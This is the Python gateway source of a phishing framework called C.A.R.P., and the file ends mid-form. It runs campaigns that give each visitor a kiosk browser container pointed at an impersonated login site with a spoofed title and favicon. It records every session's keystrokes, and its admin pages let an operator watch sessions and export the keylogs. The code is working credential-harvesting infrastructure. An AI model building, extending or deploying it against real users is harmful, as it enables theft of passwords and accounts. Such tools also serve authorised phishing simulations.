"""
Gateway app:
  Bootstrap (port 8080): create user container, set session cookie, redirect.
  Admin    (port 9080): tabbed UI — Sessions, Campaigns, Settings, Health.
  Heartbeat (port 9080): POST /heartbeat?session=<id> from user containers.

Campaign routing: each campaign has its own public port (e.g. 80, 81).
Traefik entrypoints web80-web99 forward to bootstrap; X-Forwarded-Port
tells bootstrap which campaign to use for the new session.
"""
import asyncio
import base64
import hmac
import io
import os
import re
import secrets
import time
import zipfile
from contextlib import asynccontextmanager
from datetime import datetime, timezone
from html import escape as html_escape
from typing import Optional

import docker
from fastapi import FastAPI, Form, Request, Response
from fastapi.responses import HTMLResponse, PlainTextResponse, RedirectResponse, StreamingResponse

from config import (
    append_audit,
    load_campaigns,
    load_last_seen,
    load_settings,
    save_campaigns,
    save_last_seen,
    save_settings,
)

# ---------------------------------------------------------------------------
# Process-level constants
# ---------------------------------------------------------------------------
BOOTSTRAP_PORT = int(os.environ.get("BOOTSTRAP_PORT", "8080"))
ADMIN_PORT = int(os.environ.get("ADMIN_PORT", "9080"))
USER_IMAGE = os.environ.get("carp_USER_IMAGE", "carp-firefox:latest")
CONTAINER_PREFIX = "carp-user-"
SESSION_COOKIE_BASE = "session"


def _session_cookie_name(port: int) -> str:
    """Per-port cookie name so campaigns don't share session state across ports."""
    return f"session_{port}"
KEYLOGS_MOUNT_DEST = "/keylogs"
ICONS_MOUNT_DEST = "/icons"
DYNAMIC_YML_PATH = "/app/dynamic.yml"
PENDING_SESSION_TTL = 10.0

NO_SESSION_SUBRESOURCE_PATHS = frozenset(
    p.lower()
    for p in (
        "site.webmanifest",
        "manifest.json",
        "favicon.ico",
        "favicon.svg",
        "apple-touch-icon.png",
        "robots.txt",
    )
)

# ---------------------------------------------------------------------------
# Runtime state (module-level; one copy per uvicorn process)
# ---------------------------------------------------------------------------
docker_client: Optional[docker.DockerClient] = None
keylogs_host_path: Optional[str] = None
icons_host_path: Optional[str] = None
gateway_network_name: Optional[str] = None

# Per-port bootstrap state (used only in bootstrap process on port 8080)
_pending_sessions: dict[int, str] = {}
_pending_ts: dict[int, float] = {}
_creating_ports: set[int] = set()
_port_locks: dict[int, asyncio.Lock] = {}

# Last-seen (used only in admin process on port 9080)
_last_seen: dict[str, float] = {}  # session_id → unix timestamp


# ---------------------------------------------------------------------------
# Admin CSS / JS (inline; no external assets)
# ---------------------------------------------------------------------------
_CSS = """
<style>
*{box-sizing:border-box;margin:0;padding:0}
:root{
  --rb-bg:#050608;
  --rb-bg-surface:#0b1018;
  --rb-bg-surface-alt:#111826;
  --rb-border:#1f2933;
  --rb-text:#e5e7eb;
  --rb-text-muted:#9ca3af;
  --rb-primary:#0d6efd;
  --rb-primary-hover:#0a58ca;
  --rb-accent:#f97316;
  --rb-accent-hover:#fdba74;
}
body{
  background:var(--rb-bg);
  color:var(--rb-text);
  font-family:'Segoe UI',system-ui,sans-serif;
  font-size:14px;
}
a{color:var(--rb-primary);text-decoration:none}
a:hover{text-decoration:underline;color:var(--rb-primary-hover)}
.navbar{
  background:var(--rb-bg-surface);
  border-bottom:1px solid var(--rb-border);
  padding:12px 24px;
  display:flex;
  align-items:center;
  gap:24px;
}
.brand{
  font-weight:700;
  font-size:16px;
  color:var(--rb-primary);
  letter-spacing:.06em;
  text-transform:none;
  position:relative;
  padding-right:14px;
}

.brand b { color: var(--rb-accent); font-weight: 700; }

.tabs{display:flex;gap:4px}
.nav-links{
  margin-left:auto;
  display:flex;
  gap:10px;
  font-size:13px;
  align-items:center;
}
.nav-link{color:var(--rb-accent)}
.nav-link:hover{color:var(--rb-accent-hover);text-decoration:none}
.tab{
  padding:6px 14px;
  border-radius:999px;
  color:var(--rb-text-muted);
  font-weight:500;
  font-size:13px;
  border:1px solid transparent;
}
.tab:hover{
  background:#111827;
  color:var(--rb-text);
  text-decoration:none;
}
.tab.active{
  background:var(--rb-primary);
  border-color:var(--rb-primary);
  color:#fff;
}
.content{padding:24px;max-width:1200px;margin:0 auto}
h1{font-size:18px;font-weight:600;margin-bottom:16px}
.section-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:16px}
table{width:100%;border-collapse:collapse}
th{
  background:var(--rb-bg-surface);
  color:var(--rb-text-muted);
  font-weight:500;
  padding:9px 12px;
  text-align:left;
  border-bottom:1px solid var(--rb-border);
  font-size:12px;
  text-transform:uppercase;
  letter-spacing:.04em;
}
td{
  padding:9px 12px;
  border-bottom:1px solid #111827;
  font-size:13px;
  vertical-align:middle;
}
tr:hover td{background:#111827}
.btn{
  display:inline-flex;
  align-items:center;
  padding:6px 14px;
  border-radius:999px;
  font-size:13px;
  font-weight:500;
  cursor:pointer;
  border:1px solid transparent;
  text-decoration:none;
  background:none;
}
.btn-primary{
  background:var(--rb-primary);
  border-color:var(--rb-primary);
  color:#fff;
}
.btn-primary:hover{
  background:var(--rb-primary-hover);
  border-color:var(--rb-primary-hover);
}
.btn-danger{background:#b91c1c;border-color:#b91c1c;color:#fff}
.btn-danger:hover{background:#dc2626}
.btn-secondary{
  background:#111827;
  border-color:var(--rb-border);
  color:var(--rb-text);
}
.btn-secondary:hover{background:#1b2534}
.btn-sm{padding:3px 10px;font-size:12px}
.btn-link{color:var(--rb-primary);padding:0;border:none;cursor:pointer;font-size:13px}
.btn-link:hover{text-decoration:underline;color:var(--rb-primary-hover)}
.bulk{display:flex;gap:8px;margin-bottom:14px;align-items:center;flex-wrap:wrap}
.badge{display:inline-block;padding:2px 8px;border-radius:12px;font-size:11px;font-weight:600}
.badge-green{background:#1a3a2a;color:#3fb950}
.badge-yellow{background:#3a2e0a;color:#d29922}
.badge-gray{background:#21262d;color:#8b949e}
.form-group{margin-bottom:14px}
label{
  display:block;
  margin-bottom:4px;
  color:var(--rb-text-muted);
  font-size:11px;
  font-weight:600;
  text-transform:uppercase;
  letter-spacing:.05em;
}
input[type=text],input[type=url],input[type=number],input[type=password],select{
  width:100%;
  padding:7px 10px;
  background:#020617;
  border:1px solid var(--rb-border);
  border-radius:6px;
  color:var(--rb-text);
  font-size:13px;
}
input:focus,select:focus{
  outline:none;
  border-color:var(--rb-primary);
  box-shadow:0 0 0 1px rgba(13,110,253,.5);
}
.card{
  background:var(--rb-bg-surface-alt);
  border:1px solid var(--rb-border);
  border-radius:10px;
  padding:16px;
  margin-bottom:16px;
  box-shadow:rgba(0,0,0,0.35) 0 10px 18px -12px;
}
.card-title{
  font-size:12px;
  font-weight:600;
  color:var(--rb-text-muted);
  text-transform:uppercase;
  letter-spacing:.08em;
  margin-bottom:6px;
}
.card-value{font-size:22px;font-weight:700}
.card-sub{font-size:12px;color:var(--rb-text-muted);margin-top:4px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:12px;margin-bottom:20px}
.alert{padding:10px 16px;border-radius:6px;margin-bottom:16px;font-size:13px}
.alert-success{background:#1a3a2a;border:1px solid #238636;color:#3fb950}
.alert-error{background:#3a1a1a;border:1px solid #b91c1c;color:#f87171}
.link-row{display:flex;align-items:center;gap:6px}
.link-row input{flex:1;font-family:monospace;font-size:12px;background:#020617;color:var(--rb-text)}
.overlay{display:none;position:fixed;inset:0;background:rgba(0,0,0,.6);z-index:100;align-items:center;justify-content:center}
.modal{
  background:var(--rb-bg-surface-alt);
  border:1px solid var(--rb-border);
  border-radius:10px;
  padding:24px;
  width:480px;
  max-width:95vw;
}
.modal h2{font-size:16px;margin-bottom:16px}
.modal-footer{display:flex;gap:8px;justify-content:flex-end;margin-top:16px}
.mono{font-family:monospace;font-size:12px;color:var(--rb-text-muted)}
</style>
"""

_JS = """
<script>
function openModal(){document.getElementById('camp-modal').style.display='flex'}
function closeModal(){document.getElementById('camp-modal').style.display='none'}
function addCampaign(){
  document.getElementById('modal-heading').textContent='Add Campaign';
  document.getElementById('cf').reset();
  document.getElementById('cf-action').value='add';
  document.getElementById('cf-id').readOnly=false;
  openModal();
}
function editCampaign(id,name,port,url,title,favicon){
  document.getElementById('modal-heading').textContent='Edit Campaign';
  document.getElementById('cf-action').value='edit';
  document.getElementById('cf-id').value=id;
  document.getElementById('cf-id').readOnly=true;
  document.getElementById('cf-name').value=name;
  document.getElementById('cf-port').value=port;
  document.getElementById('cf-url').value=url;
  document.getElementById('cf-title').value=title;
  document.getElementById('cf-favicon').value=favicon;
  openModal();
}
function copyLink(text){
  navigator.clipboard.writeText(text).catch(()=>{});
  var btn=event.target;var orig=btn.textContent;btn.textContent='Copied!';
  setTimeout(function(){btn.textContent=orig},1500);
}
document.addEventListener('DOMContentLoaded',function(){
  var sa=document.getElementById('select-all');
  if(sa)sa.addEventListener('change',function(){
    document.querySelectorAll('.sc').forEach(function(c){c.checked=sa.checked});
  });
});
</script>
"""


# ---------------------------------------------------------------------------
# HTML layout helper
# ---------------------------------------------------------------------------
def _layout(title: str, active: str, body: str, msg: str = "", msg_type: str = "success") -> str:
    tabs = [
        ("Sessions", "/admin", "sessions"),
        ("Campaigns", "/admin/campaigns", "campaigns"),
        ("Settings", "/admin/settings", "settings"),
        ("Health", "/admin/health", "health"),
        ('Github', 'https://github.com/rootandbeer/carp', 'github'),
        ('root&beer', 'https://rootandbeer.com', 'root&beer'),
    ]
    nav = "".join(
        f'<a href="{u}" class="tab{" active" if active == k else ""}">{n}</a>'
        for n, u, k in tabs
    )
    flash = f'<div class="alert alert-{msg_type}">{html_escape(msg)}</div>' if msg else ""
    return f"""<!DOCTYPE html>
<html lang="en">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{html_escape(title)} – root&beer: Catch&Release Phramework</title>{_CSS}</head>
<body>
<nav class="navbar"><span class="brand"><B>C.A.R.P.:</B> Catch&Release Phramework</span>
<div class="tabs">{nav}</div>
  <div class="nav-links">
    <a href="https://rootandbeer.com" target="_blank" rel="noopener" class="nav-link">rootandbeer.com</a> |
    <a href="https://github.com/rootandbeer/carp" target="_blank" rel="noopener" class="nav-link">GitHub</a>
  </div>
</nav>
<main class="content">{flash}{body}</main>
{_JS}
</body></html>"""


# ---------------------------------------------------------------------------
# Traefik dynamic config generation
# ---------------------------------------------------------------------------
def write_dynamic_yml(campaigns: list[dict]) -> None:
    """Generate /app/dynamic.yml with a router per campaign port → bootstrap."""
    lines = ["http:", "  routers:"]
    for c in campaigns:
        port = int(c["port"])
        safe_id = re.sub(r"[^a-zA-Z0-9-]", "-", str(c.get("id", port)))
        lines += [
            f"    campaign-{safe_id}:",
            f'      rule: "PathPrefix(`/`)"',
            f"      priority: 1",
            f"      service: bootstrap",
            f"      entryPoints:",
            f"        - web{port}",
        ]
    if not campaigns:
        # Backward-compat: if no campaigns, route port 80 to bootstrap
        lines += [
            "    campaign-default:",
            '      rule: "PathPrefix(`/`)"',
            "      priority: 1",
            "      service: bootstrap",
            "      entryPoints:",
            "        - web80",
        ]
    lines += [
        "  services:",
        "    bootstrap:",
        "      loadBalancer:",
        "        servers:",
        '          - url: "http://127.0.0.1:8080"',
        "        passHostHeader: true",
    ]
    content = "\n".join(lines) + "\n"
    tmp = DYNAMIC_YML_PATH + ".tmp"
    with open(tmp, "w") as f:
        f.write(content)
    os.replace(tmp, DYNAMIC_YML_PATH)


# ---------------------------------------------------------------------------
# Docker helpers
# ---------------------------------------------------------------------------
def discover_host_paths_and_network() -> None:
    global keylogs_host_path, icons_host_path, gateway_network_name
    cid = os.environ.get("HOSTNAME")
    if not cid or not docker_client:
        return
    try:
        container = docker_client.containers.get(cid)
        for m in container.attrs.get("Mounts") or []:
            dest = m.get("Destination") or m.get("Type")
            if dest == KEYLOGS_MOUNT_DEST:
                keylogs_host_path = m.get("Source")
            elif dest == ICONS_MOUNT_DEST:
                icons_host_path = m.get("Source")
        nets = container.attrs.get("NetworkSettings", {}).get("Networks") or {}
        if nets:
            gateway_network_name = next(iter(nets.keys()))
    except Exception:
        pass


def get_session_from_cookie(cookie_header: Optional[str], port: int = 80) -> Optional[str]:
    """Read the per-port session cookie (session_<port>=<id>)."""
    if not cookie_header:
        return None
    cookie_name = _session_cookie_name(port)
    for part in cookie_header.split(";"):
        part = part.strip()
        if part.startswith(f"{cookie_name}="):
            val = part[len(cookie_name) + 1:].strip()
            if val and re.match(r"^[A-Za-z0-9_-]+$", val):
                return val
    return None


def container_exists_for_session(session: str) -> bool:
    if not docker_client:
        return False
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                return True
    except Exception:
        pass
    return False


async def container_exists_for_session_retry(session: str) -> bool:
    for _ in range(4):
        if container_exists_for_session(session):
            return True
        await asyncio.sleep(0.5)
    return False


def _parse_created_ts(created_str: str) -> float:
    try:
        dt = datetime.strptime(created_str, "%Y-%m-%d %H:%M:%S")
        return dt.replace(tzinfo=timezone.utc).timestamp()
    except Exception:
        return time.time()


def _format_last_seen(ts: Optional[float]) -> str:
    if ts is None:
        return "—"
    age = time.time() - ts
    if age < 60:
        return f"{int(age)}s ago"
    if age < 3600:
        return f"{int(age / 60)}m ago"
    return f"{int(age / 3600)}h ago"


def list_user_containers() -> list[dict]:
    if not docker_client:
        return []
    out = []
    try:
        for c in docker_client.containers.list(filters={"label": "carp.session"}):
            session = c.labels.get("carp.session")
            if not session or c.status != "running":
                continue
            created = c.attrs.get("Created", "")[:19].replace("T", " ")
            created_ts = _parse_created_ts(created)
            out.append({
                "session_id": session,
                "container_name": c.name,
                "created_time": created,
                "created_ts": created_ts,
                "last_seen": _format_last_seen(_last_seen.get(session)),
                "last_seen_ts": _last_seen.get(session),
                "campaign_id": c.labels.get("carp.campaign", ""),
                "campaign_port": c.labels.get("carp.port", "80"),
            })
    except Exception:
        pass
    return out


def get_container_campaign_port(session: str) -> int:
    if not docker_client:
        return 80
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                return int(c.labels.get("carp.port", "80"))
    except Exception:
        pass
    return 80


def get_container_ip(session: str) -> Optional[str]:
    if not docker_client:
        return None
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                nets = c.attrs.get("NetworkSettings", {}).get("Networks") or {}
                if gateway_network_name and gateway_network_name in nets:
                    return nets[gateway_network_name].get("IPAddress")
                if nets:
                    return next(iter(nets.values())).get("IPAddress")
    except Exception:
        pass
    return None


def kill_container(session: str) -> bool:
    if not docker_client:
        return False
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            c.stop(timeout=5)
            c.remove()
            return True
    except Exception:
        pass
    return False


def list_icon_files() -> list[str]:
    try:
        return sorted(
            f for f in os.listdir(ICONS_MOUNT_DEST)
            if os.path.isfile(os.path.join(ICONS_MOUNT_DEST, f))
        )
    except OSError:
        return []


def create_user_container(session: str, campaign: Optional[dict]) -> None:
    if not docker_client or not keylogs_host_path:
        raise RuntimeError("Docker or keylogs path not configured")
    keylog_file_host = f"{keylogs_host_path.rstrip('/')}/{session}.txt"
    try:
        open(os.path.join(KEYLOGS_MOUNT_DEST, f"{session}.txt"), "a").close()
    except OSError:
        pass
    volumes = [f"{keylog_file_host}:/opt/carp-keylogs/keylog.txt:rw"]
    if icons_host_path:
        volumes.append(f"{icons_host_path.rstrip('/')}:/opt/carp-custom-icons:ro")

    if campaign:
        title = campaign.get("website_title", "")
        favicon = campaign.get("favicon_filename", "")
        url = campaign.get("website_url", "")
        campaign_id = campaign.get("id", "")
        campaign_port = str(campaign.get("port", 80))
    else:
        title = os.environ.get("WEBSITE_TITLE", "")
        favicon = os.environ.get("WEBSITE_FAVICON", "")
        url = os.environ.get("WEBSITE_URL", "")
        campaign_id = ""
        campaign_port = "80"

    # Build heartbeat URL using gateway hostname (accessible from Docker network)
    heartbeat_url = f"http://carp-gateway:{ADMIN_PORT}/heartbeat"

    env = {
        "APP_NAME": title,
        "FAVICON_FILENAME": favicon,
        "FF_OPEN_URL": url,
        "FF_KIOSK": "1",
        "TITLE": title,
        "carp_SESSION_ID": session,
        "GATEWAY_HEARTBEAT_URL": heartbeat_url,
    }
    # Per-port cookie name prevents cross-campaign cookie collisions
    cookie_name = _session_cookie_name(int(campaign_port))
    cookie_regex = f"{cookie_name}={re.escape(session)}"
    labels = {
        f"traefik.http.routers.user-{session}.rule": f'HeaderRegexp(`Cookie`, `{cookie_regex}`)',
        f"traefik.http.routers.user-{session}.priority": "10",
        f"traefik.http.routers.user-{session}.service": f"user-{session}",
        # Restrict this router to the campaign's entrypoint so it never
        # matches requests arriving on a different campaign's port.
        f"traefik.http.routers.user-{session}.entryPoints": f"web{campaign_port}",
        f"traefik.http.services.user-{session}.loadbalancer.server.port": "5800",
        "carp.session": session,
        "carp.campaign": campaign_id,
        "carp.port": campaign_port,
    }
    docker_client.containers.run(
        image=USER_IMAGE,
        name=f"{CONTAINER_PREFIX}{session}",
        environment=env,
        labels=labels,
        volumes=volumes,
        network=gateway_network_name or "carp_ephemeral_net",
        detach=True,
        remove=False,
        shm_size=2 * 1024 * 1024 * 1024,
    )


# ---------------------------------------------------------------------------
# Per-port bootstrap helpers
# ---------------------------------------------------------------------------
def _get_port_lock(port: int) -> asyncio.Lock:
    if port not in _port_locks:
        _port_locks[port] = asyncio.Lock()
    return _port_locks[port]


def get_forwarded_port(request: Request) -> int:
    fwd = request.headers.get("x-forwarded-port", "")
    if fwd:
        try:
            return int(fwd.split(",")[0].strip())
        except ValueError:
            pass
    server = request.scope.get("server")
    return int(server[1]) if server else 80


def get_campaign_for_port(port: int) -> Optional[dict]:
    for c in load_campaigns():
        if int(c.get("port", 0)) == port:
            return c
    return None


async def _create_container_background(port: int, campaign: Optional[dict]) -> None:
    global _creating_ports
    try:
        lock = _get_port_lock(port)
        async with lock:
            now = time.time()
            if port in _pending_sessions and (now - _pending_ts.get(port, 0)) < PENDING_SESSION_TTL:
                return
            settings = load_settings()
            if settings["max_sessions"] > 0:
                if len(list_user_containers()) >= settings["max_sessions"]:
                    return
            session = secrets.token_urlsafe(16)
            await asyncio.to_thread(create_user_container, session, campaign)
            _pending_sessions[port] = session
            _pending_ts[port] = time.time()
    except Exception:
        pass
    finally:
        _creating_ports.discard(port)


# ---------------------------------------------------------------------------
# Admin auth dependency
# ---------------------------------------------------------------------------
def _check_admin_auth(request: Request) -> Optional[Response]:
    """Return a 401 Response if admin_password is set and auth fails; None if OK."""
    password = load_settings().get("admin_password", "")
    if not password:
        return None
    auth = request.headers.get("authorization", "")
    if auth.startswith("Basic "):
        try:
            decoded = base64.b64decode(auth[6:]).decode("utf-8")
            _, _, provided = decoded.partition(":")
            if hmac.compare_digest(provided.encode(), password.encode()):
                return None
        except Exception:
            pass
    return Response(
        content="Unauthorized",
        status_code=401,
        headers={"WWW-Authenticate": 'Basic realm="carp Admin"'},
    )


def _is_admin(request: Request) -> bool:
    server = request.scope.get("server")
    if server:
        return int(server[1]) == ADMIN_PORT
    return False


# ---------------------------------------------------------------------------
# Background task: periodic last_seen flush
# ---------------------------------------------------------------------------
async def _flush_last_seen_loop() -> None:
    while True:
        await asyncio.sleep(30)
        try:
            save_last_seen(dict(_last_seen))
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Lifespan
# ---------------------------------------------------------------------------
@asynccontextmanager
async def lifespan(app: FastAPI):
    global docker_client, _last_seen
    try:
        docker_client = docker.from_env()
        discover_host_paths_and_network()
    except Exception:
        docker_client = None

    # Load persisted last_seen (admin process will actually use this)
    try:
        _last_seen.update(load_last_seen())
    except Exception:
        pass

    # Generate initial dynamic.yml from current campaigns
    try:
        write_dynamic_yml(load_campaigns())
    except Exception:
        pass

    # Start periodic last_seen flush (only meaningful in admin process)
    flush_task = asyncio.create_task(_flush_last_seen_loop())
    yield
    flush_task.cancel()
    try:
        save_last_seen(dict(_last_seen))
    except Exception:
        pass
    if docker_client:
        docker_client.close()


app = FastAPI(lifespan=lifespan)


# ===========================================================================
# ADMIN ROUTES
# ===========================================================================

# ---------------------------------------------------------------------------
# Sessions tab
# ---------------------------------------------------------------------------
@app.get("/admin", response_class=HTMLResponse)
async def admin_sessions(request: Request, msg: str = "", msg_type: str = "success"):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    rows = list_user_containers()
    table_rows = ""
    for r in rows:
        sid = r["session_id"]
        short = sid[:12] + "…"
        cmp = html_escape(r["campaign_id"] or "—")
        port = html_escape(r["campaign_port"])
        table_rows += (
            f'<tr>'
            f'<td><input type="checkbox" class="sc" name="sessions" value="{html_escape(sid)}"></td>'
            f'<td><span class="mono" title="{html_escape(sid)}">{short}</span></td>'
            f'<td>{cmp}</td>'
            f'<td>{port}</td>'
            f'<td class="mono">{html_escape(r["created_time"])}</td>'
            f'<td>{html_escape(r["last_seen"])}</td>'
            f'<td><a href="/admin/view-frame/{html_escape(sid)}" target="_blank" class="btn btn-secondary btn-sm">View</a></td>'
            f'<td><a href="/admin/keylog/{html_escape(sid)}" target="_blank" class="btn btn-secondary btn-sm">Keylog</a></td>'
            f'</tr>'
        )

    count = len(rows)
    body = f"""
<div class="section-header">
  <h1>Sessions <span class="badge badge-{"green" if count else "gray"}">{count} running</span></h1>
  <a href="/admin/export/keylogs.zip" class="btn btn-secondary">⬇ Export All Keylogs (ZIP)</a>
</div>
<form method="post" id="bulk-form">
<div class="bulk">
  <label style="display:flex;align-items:center;gap:6px;color:#8b949e;cursor:pointer">
    <input type="checkbox" id="select-all"> Select all
  </label>
  <button class="btn btn-danger btn-sm" formaction="/admin/kill-selected"
    onclick="return confirm('Kill selected sessions?')">Kill Selected</button>
  <button class="btn btn-danger btn-sm" formaction="/admin/kill-all"
    onclick="return confirm('Kill ALL running sessions?')">Kill All</button>
  <button class="btn btn-secondary btn-sm" formaction="/admin/kill-idle"
    onclick="return confirm('Kill all idle sessions?')">Kill Idle</button>
</div>
<table>
  <thead><tr>
    <th style="width:32px"></th>
    <th>Session</th><th>Campaign</th><th>Port</th>
    <th>Created</th><th>Last Seen</th>
    <th>View</th><th>Keylog</th>
  </tr></thead>
  <tbody>{table_rows if table_rows else "<tr><td colspan='9' style='color:#8b949e;text-align:center;padding:24px'>No active sessions</td></tr>"}</tbody>
</table>
</form>"""
    return HTMLResponse(_layout("Sessions", "sessions", body, msg, msg_type))


# ---------------------------------------------------------------------------
# Campaigns tab
# ---------------------------------------------------------------------------
@app.get("/admin/campaigns", response_class=HTMLResponse)
async def admin_campaigns(request: Request, msg: str = "", msg_type: str = "success"):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    campaigns = load_campaigns()
    settings = load_settings()
    pmin = settings["port_range_min"]
    pmax = settings["port_range_max"]
    hostname = request.url.hostname or "localhost"
    icons = list_icon_files()

    rows = ""
    for c in campaigns:
        cid = html_escape(str(c.get("id", "")))
        name = html_escape(str(c.get("name", "")))
        port = int(c.get("port", 0))
        url = html_escape(str(c.get("website_url", "")))
        title = html_escape(str(c.get("website_title", "")))
        favicon = html_escape(str(c.get("favicon_filename", "")))
        link = f"http://{hostname}:{port}"
        link_esc = html_escape(link)
        # JS-safe values for onclick
        js_id = cid.replace("'", "\\'")
        js_name = name.replace("'", "\\'")
        js_url = url.replace("'", "\\'")
        js_title = title.replace("'", "\\'")
        js_favicon = favicon.replace("'", "\\'")
        rows += (
            f"<tr>"
            f"<td><span class='mono'>{cid}</span></td>"
            f"<td>{name}</td>"
            f"<td><span class='badge badge-green'>:{port}</span></td>"
            f"<td class='mono' style='font-size:11px;max-width:180px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap'>{url}</td>"
            f"<td>{title}</td>"
            f"<td>{favicon if favicon else '—'}</td>"
            f"<td><div class='link-row'>"
            f"<input type='text' readonly value='{link_esc}' style='width:160px'>"
            f"<button type='button' class='btn btn-secondary btn-sm' onclick=\"copyLink('{link_esc}')\">Copy</button>"
            f"</div></td>"
            f"<td style='white-space:nowrap'>"
            f"<button type='button' class='btn btn-secondary btn-sm' "
            f"onclick=\"editCampaign('{js_id}','{js_name}',{port},'{js_url}','{js_title}','{js_favicon}')\">Edit</button> "
            f"<form method='post' action='/admin/campaigns/delete/{cid}' style='display:inline'>"
            f"<button class='btn btn-danger btn-sm' onclick=\"return confirm('Delete campaign {cid}?')\">Delete</button></form>"
            f"</td></tr>"
        )

    icon_opts = "<option value=''>— none —</option>" + "".join(
        f"<option value='{html_escape(f)}'>{html_escape(f)}</option>" for f in icons
    )

    body = f"""
<div class="section-header">
  <h1>Campaigns</h1>
  <button type="button" class="btn btn-primary" onclick="addCampaign()">+ Add Campaign</button>
</div>
<table>
  <thead><tr>
    <th>ID</th><th>Name</th><th>Port</th><th>Target URL</th>
    <th>Page Title</th><th>Favicon</th><th>Entry Link</th><th>Actions</th>
  </tr></thead>
  <tbody>{rows if rows else "<tr><td colspan='8' style='color:#8b949e;text-align:center;padding:24px'>No campaigns yet — add one to get started</td></tr>"}</tbody>
</table>

<div class="overlay" id="camp-modal" onclick="if(event.target===this)closeModal()">
  <div class="modal">
    <h2 id="modal-heading">Campaign</h2>
    <form method="post" action="/admin/campaigns/save" id="cf">
      <input type="hidden" name="action" id="cf-action" value="add">
      <div class="form-group">
        <label>ID (slug, e.g. bank1)</label>
        <input type="text" name="id" id="cf-id" placeholder="bank1" pattern="[a-zA-Z0-9-]+" required>
      </div>
      <div class="form-group">
        <label>Name</label>
        <input type="text" name="name" id="cf-name" required>
      </div>
      <div class="form-group">
        <label>Port ({pmin}–{pmax})</label>
        <input type="number" name="port" id="cf-port" min="{pmin}" max="{pmax}" required>
      </div>
      <div class="form-group">
        <label>Target URL</label>
        <input type="url" name="website_url" id="cf-url" placeholder="https://login.example.com" required>
      </div>
      <div class="form-group">
        <label>Page Title</label>
        <input type="text" name="website_title" id="cf-title" required>
      </div>
      <div class="form-group">
        <label>Favicon (from ./icons)</label>
        <select name="favicon_filename" id="cf-favicon">{icon_opts}</select>
      </div>
      <div class="modal-footer">
        <button type="button" onclick="closeModal()" class="btn btn-secondary">Cancel</button>
        <button type="submit" class="btn btn-primary">Save</button>
      </div>
    </form>
  </div>
</div>"""
    return HTMLResponse(_layout("Campaigns", "campaigns", body, msg, msg_type))


@app.post("/admin/campaigns/save")
async def admin_campaigns_save(
    request: Request,
    action: str = Form(...),
    id: str = Form(...),
    name: str = Form(...),
    port: int = Form(...),
    website_url: str = Form(...),
    website_title: str = Form(...),
    favicon_filename: str = Form(""),
):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    id = id.strip()
    if not re.match(r"^[a-zA-Z0-9-]+$", id):
        return RedirectResponse(
            f"/admin/campaigns?msg=Invalid+ID+(alphanumeric+and+hyphens+only)&msg_type=error",
            status_code=303,
        )

    settings = load_settings()
    pmin, pmax = settings["port_range_min"], settings["port_range_max"]
    if not (pmin <= port <= pmax):
        return RedirectResponse(
            f"/admin/campaigns?msg=Port+must+be+between+{pmin}+and+{pmax}&msg_type=error",
            status_code=303,
        )

    campaigns = load_campaigns()

    if action == "add":
        if any(c["id"] == id for c in campaigns):
            return RedirectResponse(
                "/admin/campaigns?msg=Campaign+ID+already+exists&msg_type=error",
                status_code=303,
            )
        if any(int(c["port"]) == port for c in campaigns):
            return RedirectResponse(
                f"/admin/campaigns?msg=Port+{port}+already+in+use&msg_type=error",
                status_code=303,
            )
        campaigns.append({
            "id": id,
            "name": name,
            "port": port,
            "website_url": website_url,
            "website_title": website_title,
            "favicon_filename": favicon_filename,
        })
        append_audit(f"campaign add id={id} port={port}")
    else:  # edit
        found = False
        for c in campaigns:
            if c["id"] == id:
                if any(int(x["port"]) == port and x["id"] != id for x in campaigns):
                    return RedirectResponse(
                        f"/admin/campaigns?msg=Port+{port}+already+in+use&msg_type=error",
                        status_code=303,
                    )
                c.update({
                    "name": name,
                    "port": port,
                    "website_url": website_url,
                    "website_title": website_title,
                    "favicon_filename": favicon_filename,
                })
                found = True
                break
        if not found:
            return RedirectResponse(
                "/admin/campaigns?msg=Campaign+not+found&msg_type=error",
                status_code=303,
            )
        append_audit(f"campaign edit id={id} port={port}")

    save_campaigns(campaigns)
    write_dynamic_yml(campaigns)
    return RedirectResponse("/admin/campaigns?msg=Saved&msg_type=success", status_code=303)


@app.post("/admin/campaigns/delete/{campaign_id}")
async def admin_campaigns_delete(request: Request, campaign_id: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    campaigns = load_campaigns()
    new = [c for c in campaigns if c["id"] != campaign_id]
    if len(new) == len(campaigns):
        return RedirectResponse(
            "/admin/campaigns?msg=Campaign+not+found&msg_type=error", status_code=303
        )
    save_campaigns(new)
    write_dynamic_yml(new)
    append_audit(f"campaign delete id={campaign_id}")
    return RedirectResponse("/admin/campaigns?msg=Deleted&msg_type=success", status_code=303)


# ---------------------------------------------------------------------------
# Settings tab
# ---------------------------------------------------------------------------
@app.get("/admin/settings", response_class=HTMLResponse)
async def admin_settings_page(request: Request, msg: str = "", msg_type: str = "success"):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    s = load_settings()
    body = f"""
<h1>Settings</h1>
<form method="post" action="/admin/settings/save" style="max-width:480px">
  <div class="card">
    <div class="card-title">Campaign Ports</div>
    <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px">
      <div class="form-group">
        <label>Min Port</label>
        <input type="number" name="port_range_min" value="{s['port_range_min']}" min="1" max="65534" required>
      </div>
      <div class="form-group">
        <label>Max Port</label>
        <input type="number" name="port_range_max" value="{s['port_range_max']}" min="2" max="65535" required>
